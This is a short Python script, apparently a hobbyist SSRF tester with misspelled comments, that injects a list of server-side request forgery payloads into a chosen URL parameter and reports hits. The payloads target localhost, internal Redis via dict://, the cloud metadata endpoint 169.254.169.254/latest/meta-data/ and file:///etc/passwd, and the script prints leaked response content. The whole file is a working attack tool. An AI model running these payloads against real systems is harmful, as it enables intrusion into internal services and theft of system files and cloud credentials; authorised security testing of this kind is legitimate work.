# conving a server to make a request for the attacjer SSRF 

# importing Requeston becaise off course daaaaah 
import   requests

# storing  SSRF payloads in   a list to be looped 
ssrf_payloads = [
    "http://127.0.0.1",
    "http://localhost",
    "http://169.254.169.254","http://169.254.169.254/latest/meta-data/",
    "http://[::1]",
    "file:///etc/passwd",
    "dict://127.0.0.1:6379/info",
]

# SSRF main function
def test_ssrf(url, param):
    for payload in ssrf_payloads: # looping through SSRF  payloas
       # Errro handling 
        try:
            # HTTP  GET request
            r = requests.get(url, params={param: payload}, timeout=5)

            # OUTPUT status code and payload
            print(f"[{r.status_code}] {payload[:40]} len={len(r.text)}")
            
            # Actual Detection in HTTP reponse info 
            if "root:" in r.text or "metadata" in r.text.lower():
                print(f"[!!!] SSRF confirmed!")
                print(r.text[:300])
        # for any other Error Output Error
        except Exception as e:
            print(f"Error: {e}")